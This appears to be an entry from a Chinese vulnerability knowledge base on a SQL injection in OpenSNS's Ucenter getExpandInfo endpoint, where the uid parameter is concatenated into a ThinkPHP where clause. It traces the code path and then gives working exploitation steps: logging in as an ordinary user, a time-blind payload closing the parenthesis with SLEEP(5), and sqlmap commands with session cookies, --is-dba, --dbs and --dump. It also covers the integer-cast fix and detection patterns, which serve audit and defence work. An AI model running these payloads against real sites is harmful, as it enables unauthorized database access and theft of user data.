---
id: web-generic-sqli-opensns-ucenter-getexpandinfo-uid
title: OpenSNS 前台 SQL 注入：Ucenter getExpandInfo → _profile_group_list → getRoleFieldIds 把 $uid 直拼进 ThinkPHP 字符串 where('uid=' . $uid)
type: scenario
domain: web
path: web/generic/sqli
technique: opensns-ucenter-getexpandinfo-uid-sqli
tags:
- php
- opensns
- thinkphp
- sqli
- where-concat
- time-blind
- sqlmap
- cms
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1297
  verified_at: '2026-12-15T08:12:08+08:00'
  notes: 已对照原文核对：IndexController getExpandInfo→_profile_group_list→getRoleFieldIds 第168行 M('member')->where('uid='.$uid) 拼接、调试 SQL 与 (uid=1) 括号闭合 payload uid=1) AND SLEEP(5)--、登录后带 Cookie 的 sqlmap 结果（--is-dba True、当前库 opensns）、修复 (int)$uid 及 11 张图均与原文一致；未实测；另有同 CMS 不同入口/不同 sink 的既有卡（Config 的 getNeedQueryData），非同一链
url: /docs/web/generic/sqli/web-generic-sqli-opensns-ucenter-getexpandinfo-uid/
draft: false
kb_aliases:
- OpenSNS SQL 注入
- getExpandInfo SQL 注入
- getRoleFieldIds 注入
- OpenSNS uid 参数注入
- ThinkPHP where 字符串拼接 SQL 注入
- opensns_OX_LOGGED_USER SQL注入
---

## 一句话结论

OpenSNS（ThinkPHP 框架）`Application/Ucenter/Controller/IndexController.class.php` 的 `getExpandInfo($uid)` 会经 `_profile_group_list($uid)` 调到 `getRoleFieldIds($uid)`，后者执行 `M('member')->where('uid=' . $uid)->field('show_role')->select()`——`$uid` 来自 GET 参数 `uid` 且未做类型转换，被直接拼进 ThinkPHP 字符串 where 条件，形成前台 SQL 注入（任意注册登录用户即可触发，sqlmap 带登录 Cookie 跑出时间盲注，`--is-dba` 为 True、当前库 `opensns`）。修复为 `where('uid=' . (int)$uid)`。

## 原理

- **调用链**：`IndexController::getExpandInfo($uid = null, $profile_group_id = null)`（图 01）→ `$this->_profile_group_list($uid)`（图 02，`$fields_list = $this->getRoleFieldIds($uid);`）→ `getRoleFieldIds($uid = null)`（图 03）。
- **注入点**：`getRoleFieldIds()` 第 168 行（图 03/04）：
  ```php
  $roleid = M('member')->where('uid=' . $uid)->field('show_role')->select();
  ```
  `$uid` 直接来自请求参数，未 `intval`；ThinkPHP 3.x 向 `where()` 传入字符串时按原样拼进 SQL 并包裹成 `(uid=1)` 形态（调试时浏览器可见 `SELECT 'show_role' FROM 'ocarter_member' WHERE (uid=1) union select (user())`，图 05）。
- **为什么括号要闭合**：TP 生成的 where 条件带左右括号，所以注入 payload 需要先闭合右括号：sqlmap 探测到的 payload 是 `uid=1) AND SLEEP(5)--`（图 08）；URL 中对应 `uid=1)*--+` 的 `)` 闭合括号、`*` 为 sqlmap 注入标记、`--+` 注释余下部分。
- **前置登录**：`getExpandInfo` 属 Ucenter 模块，需登录会话；注册普通账号登录后取 Cookie（含 `PHPSESSID`、`opensns_OX_LOGGED_USER` 等）交给 sqlmap 即可。
- **调试方法（图 04）**：在 `getRoleFieldIds` 临时加 `print M('member')->getLastSql(); print_r($roleid); exit;` 直接看拼接后的 SQL 与返回。
- **修复（图 11）**：把 168 行改为 `M('member')->where('uid=' . (int)$uid)->field('show_role')->select();`（强制整型）。

## 触发条件

- 目标运行 OpenSNS（ThinkPHP）；存在可注册/登录的普通账号（或已有任何有效登录 Cookie）。
- 能访问 `index.php?s=/ucenter/index/getExpandInfo&uid=...`，`uid` 参数可控。
- 未对 `uid` 做整型/白名单过滤（未打修复补丁）；后端 MySQL；无 WAF 拦截 SLEEP/注释等特征。

## 利用步骤

1. 注册并登录一个普通账号（图 06/07），从浏览器/Cookie 中取 `PHPSESSID` 与 `opensns_OX_LOGGED_USER` 等登录 Cookie。
2. 访问 `http://target/index.php?s=/ucenter/index/getExpandInfo&uid=1'` 观察报错/变化，确认 `uid` 进入 SQL。
3. 如需确认 SQL 结构，可在代码中临时 `echo M('member')->getLastSql()`（图 04/05），可见 `WHERE (uid=1)` 的括号包裹形态。
4. 用 sqlmap 带 Cookie 跑：`sqlmap.py -u "http://localhost/index.php?s=/ucenter/index/getExpandInfo&uid=1)*--+" --cookie "PHPSESSID=...; opensns_OX_LOGGED_USER=..." --dbms "mysql" --batch`（图 08：判定 URL 参数 uid 注入，Type: AND/OR time-based blind，Payload: `uid=1) AND SLEEP(5)--`）。
5. 追加 `--is-dba`（图 09：current user is DBA: True）、`--current-db`（图 10：opensns）、`--dbs/--tables/--dump` 进一步取数据。
6. 手工验证：`uid=1) AND SLEEP(5)--` 延时即可（注意 URL 编码与括号）。

## PoC

```text
# 注入 URL 形态（sqlmap 标记 * 放在 uid 值处）
http://localhost/index.php?s=/ucenter/index/getExpandInfo&uid=1)*--+

# 手工时间盲注验证
GET /index.php?s=/ucenter/index/getExpandInfo&uid=1)%20AND%20SLEEP(5)--%20HTTP/1.1
Host: target
Cookie: PHPSESSID=<登录会话>; opensns_OX_LOGGED_USER=<登录Cookie>

# 调试时回显的 SQL（原文）
SELECT 'show_role' FROM 'ocarter_member' WHERE (uid=1) union select (user())

# sqlmap
python sqlmap.py -u "http://localhost/index.php?s=/ucenter/index/getExpandInfo&uid=1)*--+" \
  --cookie "PHPSESSID=<...>; opensns_OX_LOGGED_USER=<...>" --dbms "mysql" --batch --is-dba --current-db
```

```php
// 漏洞代码（第 168 行）
$roleid = M('member')->where('uid=' . $uid)->field('show_role')->select();
// 修复
$roleid = M('member')->where('uid=' . (int)$uid)->field('show_role')->select();
```

## 变体与关联

- 同框架其它 SQL 注入卡：[[web-php-framework-thinkphp-fetchsql-union-where-sqli]]（ThinkPHP 数组 where 经 fetchSql 生成未参数化 SQL 后 UNION）、[[web-generic-sqli-thinkphp-where-exp-array-injection]]（ThinkPHP exp 数组信任）。
- 同 CMS（OpenSNS）其它漏洞：[[web-php-rce-opensns-sharebox-query-varcov-arbitrary-model-method-assert]]、[[web-generic-file-upload-opensns-admin-theme-zip-upload-webshell]]、[[web-php-opensns-theme-packagedownload-path-traversal-arbitrary-file-download]]。
- 变体：`getExpandInfo` 处 `uid` 也可走 POST/其它入口；`where('uid=' . $uid)` 换成 `where("uid=$uid")` 同理；盲注可换布尔/UNION（`union select (user())` 已验证回显）。
- 审计要点：ThinkPHP `where('field=' . $var)` 字符串形式不做参数化，应统一改数组条件 `where(array('uid'=>$uid))` 或绑定参数。

## 检测与防御

- 检测：请求 `getExpandInfo` 的 `uid` 参数出现 `)`、`--`、`#`、`SLEEP(`、`UNION`、`select` 等特征；URL 带 `uid=1)` 或含 sqlmap `*` 标记；请求时间异常（SLEEP 延时）。
- 防御：修复代码使用 `(int)$uid` 或 `where(array('uid'=>$uid))` 参数绑定；WAF 对 `SLEEP`/`UNION`/注释符做规则；限制 Ucenter 接口的异常参数；对 SQL 报错与慢查询告警；最小权限数据库账号（本例 `--is-dba True` 说明权限过大，应降权）。
